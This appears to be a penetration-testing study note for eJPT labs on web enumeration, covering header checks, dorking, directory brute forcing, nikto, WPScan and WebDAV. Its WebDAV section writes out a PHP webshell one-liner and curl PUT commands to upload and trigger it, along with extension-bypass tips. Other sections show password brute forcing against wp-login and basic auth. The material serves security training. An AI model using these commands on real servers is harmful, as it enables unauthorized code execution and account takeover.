# 03b - Web Enumeration

Run whenever port **80, 443, 8080, or 8443** is open. Web enumeration has three layers that work together — manual checks for quick wins, OSINT for what the target has already exposed publicly, and automated tools for breadth. Don't skip straight to Gobuster.

See [[gobuster]] for full flag and mode reference. See [[curl]] for full curl flag reference.

---

## Layer 1 — Manual Checks (Do These First)

Fast, zero-noise checks that often give immediate results. No tools required, leaves almost no footprint.

### robots.txt

Tells search engine crawlers which paths _not_ to index. Sites often list their most sensitive paths here trying to hide them — which makes it a goldmine.

```bash
curl http://<target>/robots.txt
```

Look for: admin panels, login pages, backup directories, API paths. Every `Disallow:` entry is worth visiting manually.

### sitemap.xml

Lists every page the site _wants_ indexed — gives you a complete map of the application structure for free.

```bash
curl http://<target>/sitemap.xml
```

### HTTP Response Headers

Headers often leak server software, framework, language, and version — all useful for finding CVEs.

```bash
curl -I http://<target>
curl -v http://<target> 2>&1 | grep -i "< "
```

Look for:

- `Server: Apache/2.4.49` → check for known vulnerabilities
- `X-Powered-By: PHP/7.2.0` → version disclosure
- `Set-Cookie: PHPSESSID=...` → confirms PHP backend
- `X-Generator: WordPress 5.8` → CMS identification

### HTTP Methods (WebDAV check)

Always check which HTTP methods the server allows — `PUT` means you may be able to upload files directly (WebDAV).

```bash
curl -X OPTIONS http://<target> -i        # lists allowed methods in the Allow: header
nmap --script http-methods -p 80 <target>
# PUT / DELETE present → WebDAV likely → see WebDAV section below
```

### Favicon Fingerprinting

If a site uses a framework's default favicon and forgets to replace it, the favicon hash identifies the framework.

```bash
curl -s http://<target>/favicon.ico | md5sum
```

Look up the hash at: `https://wiki.owasp.org/index.php/OWASP_favicon_database`

### Technology Detection

```bash
whatweb http://<target>          # CMS, frameworks, server software
whatweb -v http://<target>       # verbose output
```

---

## Layer 2 — OSINT

Finds information the target has already made public — no scanning required. Use before touching the target directly.

### Google Dorking

|Dork|What it Finds|
|---|---|
|`site:example.com`|All indexed pages|
|`site:example.com filetype:pdf`|Exposed documents|
|`site:example.com inurl:admin`|Admin paths|
|`site:example.com intitle:"index of"`|Directory listings|
|`site:example.com ext:php inurl:?`|PHP pages with parameters (SQLi candidates)|
|`"example.com" filetype:sql`|Database dumps|
|`"example.com" filetype:env`|Exposed `.env` files|

> Less relevant in eJPT labs (targets aren't indexed) but may be tested conceptually.

### Wappalyzer

Browser extension that fingerprints technologies instantly when you visit a site. Alternative: `https://www.wappalyzer.com/lookup/`

### Wayback Machine

Historical snapshots may reveal removed endpoints, old login pages, or a previous tech stack that still responds on the live server.

```
https://web.archive.org/web/*/example.com
```

### GitHub / Source Code

Developers often accidentally commit credentials, API keys, or config files to public repos.

```
org:targetcompany
"example.com" password
"example.com" api_key
.env example.com
```

Tools: **trufflehog**, **GitDorker** for automated secret scanning.

### S3 Buckets

Misconfigured buckets named after the company are often publicly readable.

```bash
curl -I https://<company>.s3.amazonaws.com
curl -I https://<company>-backup.s3.amazonaws.com
# 200 = public, 403 = private but exists, 404 = doesn't exist
```

---

## Layer 3 — Automated Discovery

Covers the breadth that manual checks and OSINT can't. Always include file extensions — without `-x`, you only find directories, not files.

### Directory & File Brute Force

```bash
# 1. Manual quick wins — do before any tools
curl -I http://<target>                  # headers — leaks server, language, version
curl http://<target>/robots.txt          # disallowed paths
curl http://<target>/sitemap.xml         # full page map
whatweb http://<target>                  # tech stack fingerprint

# 2. Vulnerability sweep — run in background
nikto -h http://<target>

# 3. Directory and file brute force
# 3.1 default / unknown stack
gobuster dir -u http://<target> -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt -x php,html,txt,bak,zip,conf,config,old,sql,env,log -t 50

# 3.2 Linux / Apache / PHP
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x php,html,txt,bak,zip,conf,log,sql,env,old 
-t 50

# 3.3 Windows / IIS
gobuster dir -u http://<target> -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt -x asp,aspx,html,txt,bak,zip,config,old -t 50

# 3.3 Java / Tomcat
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x jsp,jspx,html,txt,bak,zip,xml,war 
-t 50

# 3.4 Maximum / stuck
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x php,html,txt,bak,zip,conf,config,old,sql,env,asp,aspx,jsp,xml,json,log,ini,cfg,py,rb 
-t 50

# 4. Recursive or deeper scan if needed
feroxbuster -u http://<target> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
```

# Recursive — better for nested or JS-heavy apps

```bash
feroxbuster -u http://<target> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt

# Parameter and vhost fuzzing
ffuf -u http://<target>/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

### Subdomain Enumeration

Use when you have a real domain and working DNS.

```bash
gobuster dns -d example.com \
  -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
  -i
```

### Virtual Host Enumeration

Use when the target is an IP or lab domain — server decides which site to serve based on the `Host` header.

```bash
gobuster vhost -u http://<target> \
  -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
  --append-domain
```

> **dns vs vhost:** `dns` needs real working DNS. `vhost` works on IPs and lab environments where DNS doesn't exist.

### Vulnerability Sweep

Nikto checks for known CVEs, default files, dangerous HTTP methods, and misconfigurations. It's noisy — run it in the background while exploring manually. Any CVE it flags, cross-reference with `searchsploit`.

```bash
nikto -h http://<target>
nikto -h http://<target> -o nikto.html -Format html
```

WMAP is a Metasploit plugin that runs web vulnerability scans and stores findings in the MSF database. Useful when you're already working in msfconsole and want web enum results alongside everything else in the DB.

```bash
load wmap                       # load the plugin

wmap_sites -a http://<target>   # add a target site
wmap_sites -l                   # list added sites
wmap_targets -t http://<target> # set it as the target
wmap_targets -l                 # confirm target

wmap_run -t                     # list modules that WILL run (dry run)
wmap_run -e                     # execute the scan

wmap_vulns -l                   # list vulnerabilities found
vulns                           # also stored in the main DB
```

---

## WebDAV (HTTP PUT enabled)

WebDAV is an HTTP extension that lets clients upload and manage files over the web. If enabled with weak permissions, you can upload a webshell and get code execution. Flagged when `http-methods` shows `PUT` (and often a `/webdav/` directory).

### Detect

```bash
# Check allowed methods — PUT/DELETE = WebDAV likely
nmap --script http-methods -p 80 <target>
curl -X OPTIONS http://<target> -i          # look for PUT, DELETE, MKCOL in Allow:
curl -X OPTIONS http://<target>/webdav/ -i   # check specific paths too
```

### davtest — What Can You Upload and Execute?

`davtest` uploads test files of many types and tells you which uploaded successfully AND which actually execute — this tells you what kind of shell to plant.

```bash
davtest -url http://<target>/webdav
davtest -url http://<target>/webdav -auth user:pass    # if it needs creds

# Output shows:
# PUT     File uploaded    → these file types can be written
# EXEC    Executes         → these types RUN when requested (the ones you want)
# e.g. "EXEC .php SUCCEED" = upload a .php shell and it will run
```

### cadaver — Upload the Shell (after running davtest)

`cadaver` is an interactive WebDAV client (like an FTP client for WebDAV).

```bash
cadaver http://<target>/webdav
# authenticate if prompted, then:
# dav:/> put shell.php        # upload your webshell
# dav:/> ls                   # confirm it's there
# dav:/> exit

# Then trigger it in a browser or curl:
curl "http://<target>/webdav/shell.php?cmd=id"
```

### Upload Directly with curl (no cadaver needed)

```bash
# Simple PHP webshell → PUT it up
echo '<?php system($_GET["cmd"]); ?>' > shell.php
curl -X PUT http://<target>/webdav/shell.php --data-binary @shell.php

# With WebDAV credentials
curl -X PUT --user user:pass http://<target>/webdav/shell.php --data-binary @shell.php

# Trigger
curl "http://<target>/webdav/shell.php?cmd=whoami"
```

### Metasploit WebDAV Credential Brute Force

```bash
# If WebDAV needs auth, brute force it
use auxiliary/scanner/http/webdav_scanner    # confirm WebDAV enabled
use auxiliary/scanner/http/http_login        # brute force basic auth
```

> **The chain:** detect PUT → `davtest` to find an executable file type → upload matching webshell (cadaver or curl PUT) → browse to it for RCE → upgrade to reverse shell (see [[shells]]). If the exact executable extension is blocked, try alternates: `.php` → `.phtml`, `.php5`, `.asp` → `.aspx`, `.asa`, `.cer` (davtest reveals which work).

---

## CMS-Specific Enumeration

When `whatweb`/nikto identify a CMS, switch to CMS-specific tooling — far more effective than generic directory brute forcing.

### WordPress — WPScan

```bash
# Basic scan
wpscan --url http://<target>

# Full scan, including active detection
wpscan --url http://TARGET --enumerate u,ap,at,cb,dbe --plugins-detection aggressive

# Enumerate users, vulnerable plugins/themes
wpscan --url http://<target> --enumerate u,vp,vt

# u = users · vp = vulnerable plugins · vt = vulnerable themes · ap = all plugins
wpscan --url http://<target> --enumerate u,ap,at

# Brute force a discovered user's password against wp-login
wpscan --url http://<target> --usernames admin --passwords /usr/share/wordlists/rockyou.txt

# With API token for vulnerability data (free from wpscan.com)
wpscan --url http://<target> --enumerate vp --api-token <TOKEN>
```

> **WordPress attack chain:** enumerate users (`--enumerate u`) → brute force wp-login → admin panel → Appearance/Editor to edit a theme's PHP → insert webshell → RCE. Or a vulnerable plugin with a public exploit.

### Other CMS Tools

```bash
# Joomla
joomscan --url http://<target>
droopescan scan joomla -u http://<target>

# Drupal
droopescan scan drupal -u http://<target>

# General CMS detection
cmseek -u http://<target>
```

---

## What to Look For

|Finding|Why It Matters|
|---|---|
|Login pages (`/admin`, `/wp-admin`)|Try default creds; test for SQLi|
|File upload forms|Possible webshell upload|
|WebDAV / PUT enabled|Direct webshell upload → RCE|
|`robots.txt` / `sitemap.xml`|Reveals hidden or full path structure|
|`.env`, `config.php`, `web.config`|Database credentials|
|`backup.zip`, `db.sql`, `*.bak`|Full database or source code|
|`development.log`, `error.log`|Stack traces, credentials, internal paths|
|`/phpmyadmin`, `/adminer`|Direct database access|
|CMS detected (WordPress/Joomla/Drupal)|Switch to CMS-specific tool (wpscan etc.)|
|API endpoints (`/api/v1/`, `/graphql`)|Often lack authentication|
|403 responses|Resource exists — try alternate methods or paths|
|Framework default pages|Confirm tech stack; search for CVEs|

---

## eJPT Workflow

```bash
# 1. Manual first — free and fast
curl -I http://<target>
curl http://<target>/robots.txt
curl http://<target>/sitemap.xml
curl -X OPTIONS http://<target> -i          # check for PUT (WebDAV)
whatweb http://<target>

# 2. Automated sweep — run nikto in background
nikto -h http://<target> &

# 3. Directory and file scan
gobuster dir -u http://<target> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt \
  -x php,txt,html,bak,zip -t 50

# 4. If a CMS was detected — run its specific tool
wpscan --url http://<target> --enumerate u,vp,vt     # WordPress example

# 5. Investigate every 200 and 302
#    Try default creds on login pages
#    Download and read any exposed files
#    PUT enabled? → davtest → upload shell

# 6. Deeper scan if needed
gobuster dir -u http://<target> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -x php,txt,bak,sql -t 50 -o full_web_scan.txt

# 7. Scan interesting subdirectories recursively
gobuster dir -u http://<target>/admin/ \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt -t 50
```

---

## Summary

| Method    | Tools                                           | When                          |
| --------- | ----------------------------------------------- | ----------------------------- |
| Manual    | `curl`, `whatweb`, favicon hash, `http-methods` | Always — do first, zero noise |
| OSINT     | Google dorks, Wappalyzer, Wayback, GitHub, S3   | Real domain/company targets   |
| Automated | `gobuster`, `feroxbuster`, `ffuf`, `nikto`      | Every engagement              |
| WebDAV    | `davtest`, `cadaver`, `curl -X PUT`             | When PUT method is enabled    |
| CMS       | `wpscan`, `joomscan`, `droopescan`, `cmseek`    | When a CMS is detected        |